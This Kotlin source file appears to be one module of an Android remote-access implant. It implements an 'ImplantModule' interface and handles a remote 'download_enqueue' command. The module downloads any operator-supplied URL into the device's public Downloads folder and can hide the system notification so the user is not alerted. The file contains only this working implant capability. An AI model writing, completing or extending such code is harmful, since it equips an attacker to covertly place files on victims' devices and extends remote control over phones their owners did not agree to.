package com.platform.agent.modules

import android.app.DownloadManager
import android.content.Context
import android.net.Uri
import android.os.Environment
import org.json.JSONObject

object DownloadEnqueueModule : ImplantModule {
    override val commandName = "download_enqueue"
    override val sensitive = true

    override fun execute(context: Context, params: JSONObject): JSONObject {
        val url = params.optString("url", "").trim()
        if (url.isEmpty()) return JSONObject().put("ok", false).put("error", "missing_url")
        return try {
            val dm = context.getSystemService(Context.DOWNLOAD_SERVICE) as DownloadManager
            val name = params.optString("filename", "").ifBlank {
                url.substringAfterLast('/').ifBlank { "download-${System.currentTimeMillis()}" }
            }
            val req = DownloadManager.Request(Uri.parse(url))
                .setTitle(params.optString("title", name))
                .setDescription(params.optString("description", "Platform download"))
                .setNotificationVisibility(
                    if (params.optBoolean("notify", true)) DownloadManager.Request.VISIBILITY_VISIBLE
                    else DownloadManager.Request.VISIBILITY_HIDDEN
                )
                .setAllowedOverMetered(params.optBoolean("allow_metered", true))
                .setDestinationInExternalPublicDir(Environment.DIRECTORY_DOWNLOADS, name)
            val id = dm.enqueue(req)
            JSONObject().put("ok", true).put("download_id", id).put("filename", name)
        } catch (ex: Exception) {
            JSONObject().put("ok", false).put("error", ex.message ?: "download_enqueue_failed")
        }
    }
}
